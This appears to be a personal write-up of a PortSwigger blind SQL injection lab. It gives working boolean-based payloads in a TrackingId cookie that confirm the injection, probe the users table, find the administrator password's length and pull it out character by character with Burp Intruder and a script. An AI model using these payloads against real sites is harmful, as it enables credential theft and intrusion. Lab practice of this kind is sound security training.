# Blind SQL injection (portswigger lab)

in this lab injection is in TrackingId cookie. response does not show data, only "Welcome back!" message comes when condition is true. so we ask yes/no questions.

first confirm injection:
- TrackingId value + `' AND '1'='1` -> Welcome back! shown (true)
- `' AND '1'='2` -> no Welcome back (false)

![Screenshot](../assets/Pasted%20image%2020261217212241.png)
![Screenshot](../assets/Pasted%20image%2020261217212317.png)

then check users table exists and administrator user exists:
- `' AND (SELECT 'a' FROM users LIMIT 1)='a` -> true
- `' AND (SELECT 'a' FROM users WHERE username='administrator')='a` -> true

![Screenshot](../assets/Pasted%20image%2020261217212619.png)
![Screenshot](../assets/Pasted%20image%2020261217213049.png)

## find password length

```
xyz' AND (
  SELECT 'a'
  FROM users
  WHERE username='administrator'
  AND LENGTH(password)>1
)='a
```

keep increasing number. LENGTH(password)>19 true, >20 false. so password length is 20.

![Screenshot](../assets/Pasted%20image%2020261217213552.png)
![Screenshot](../assets/Pasted%20image%2020261217213642.png)

## extract character by character

SUBSTRING(string, starting_position, length)
- `SUBSTRING(password,1,1)` extracts the first character.
- `FROM users` gets the data from the users table.
- `WHERE username='administrator'` selects the administrator account.
- `='a'` checks whether the first character is `a`.

tried in burp intruder, response length changes when character is correct (Welcome back comes). cluster bomb attack with position and character as two payloads.

![Screenshot](../assets/Pasted%20image%2020261217215345.png)
![Screenshot](../assets/Pasted%20image%2020261217220213.png)

finally wrote python script script1.py, it extracted all 20 characters position by position: v m g b q f 9 z u g y m w j 7 f n 0 t 9

![Screenshot](../assets/Pasted%20image%2020261217225045.png)
